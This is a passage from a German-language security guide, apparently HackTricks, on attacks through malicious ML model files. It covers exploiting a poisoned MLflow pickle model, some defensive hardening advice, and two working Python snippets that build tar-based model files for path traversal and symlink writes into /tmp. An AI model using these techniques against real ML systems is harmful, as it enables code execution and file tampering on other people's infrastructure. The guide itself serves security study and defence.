Lösen Sie den Vorgang aus, der das **vorhandene Modell lädt**, etwa Vorhersage, Bewertung oder Bereitstellung. Trainieren Sie nicht zuerst erneut, da das Training das schädliche Artefakt durch ein neues Modell ersetzen kann. Ein Anwendungsfehler widerlegt eine Ausnutzung nicht: Der Reducer gibt den ganzzahligen Exit-Status des Befehls zurück, statt eines verwendbaren Modells. Beginnen Sie mit einem beobachtbaren Nebeneffekt, etwa einem ICMP- oder HTTP-Callback, und ersetzen Sie ihn anschließend durch die endgültige Payload.<sup>[[20]](#references)</sup>

Unterscheiden Sie bei der Sicherheitsüberprüfung zwischen der Berechtigung, einen Run zu erstellen, und der Berechtigung, Artefakte eines anderen Runs zu überschreiben. Überprüfen Sie die Authentifizierung und die Update-Berechtigungen pro Run, untersuchen Sie unerwartete Änderungen an `python_model.pkl` und behandeln Sie die Herkunft und Integrität des Modells als Teil der Ausführungsgrenze. Der aktuelle MLflow-Code unterstützt außerdem die Einstellung `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` und empfiehlt Artefakte mit Modellen aus Code anstelle des Ladens von cloudpickle-Daten.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Offen zugängliche Modellserver und ML-Infrastruktur

Das Laden eines schädlichen Modells ist nicht die einzige Möglichkeit, Code auf ML-Infrastruktur auszuführen. APIs zur Auftragsübermittlung, Endpunkte zur Codevalidierung und das Abrufen von Modellregistern durch selbst gehostete KI-Dienste können auch ohne Modelldatei zur Codeausführung führen. Siehe [Offen zugängliche, selbst gehostete KI-Dienste](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modelle zu Path Traversal

Wie in [**diesem Blogbeitrag**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties) kommentiert, basieren die meisten von verschiedenen KI-Frameworks verwendeten Modellformate auf Archiven, üblicherweise `.zip`. Daher ist es möglicherweise möglich, diese Formate für Path-Traversal-Angriffe auszunutzen und so beliebige Dateien auf dem System zu lesen, auf dem das Modell geladen wird.<sup>[[16]](#references)</sup>

Mit dem folgenden Code lässt sich beispielsweise ein Modell erstellen, das beim Laden eine Datei im Verzeichnis `/tmp` erstellt:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Oder mit dem folgenden Code lässt sich ein Modell erstellen, das beim Laden einen symbolischen Link zum Verzeichnis `/tmp` erstellt:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Tiefergehender Einblick: Deserialisierung von Keras-.keras-Dateien und Suche nach Gadgets

Einen gezielten Leitfaden zu den Interna von .keras, RCE über Lambda-Layer, dem Problem beliebiger Importe in Versionen ≤ 3.8 und der Suche nach Gadgets in der Allowlist nach dem Fix finden Sie hier:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [OffSec-Blog – „CVE-2024-12029 – InvokeAI: Deserialisierung nicht vertrauenswürdiger Daten“](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI-Patch-Commit 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Dokumentation zum Metasploit-Modul von Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – Sicherheitshinweise zu torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI-Blog – CVE-2025-23298: Remote-Code-Ausführung in NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI-Sicherheitshinweis: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec-Patch-Commit b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Verwundbarer Loader vor dem Patch (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Proof of Concept für einen manipulierten Checkpoint (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Loader nach dem Patch (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformer von Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Remote-Code-Ausführung mit modernen KI-/ML-Formaten und -Bibliotheken](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra-Dokumentation zu instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra-Blocklisten-Commit (Warnung vor RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – Von SQLi zu RCE: Ausnutzung des Checkpointers von LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Archive-Slip-Schwachstellen zu lukrativen KI-/ML-Bounties machen](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk-Sicherheitshinweis und PyFunc-Proof-of-Concept – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow-Quelle – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST-API – Endpunkte zum Herunter- und Hochladen von Artefakten](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly-Taxonomie zur Umgehung statischer MLTracer-Scanner](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Erkennung bösartiger Modelle mit MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch-Implementierung von Storage `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython-Pickle-Kompatibilitätszuordnung `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython-Importzuordnung `_compat_pickle`](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch-API torch.load](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx-HTTP-Zugriffsmodul: Allow-/Deny-Regeln nach dem Prinzip „erste Übereinstimmung“](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
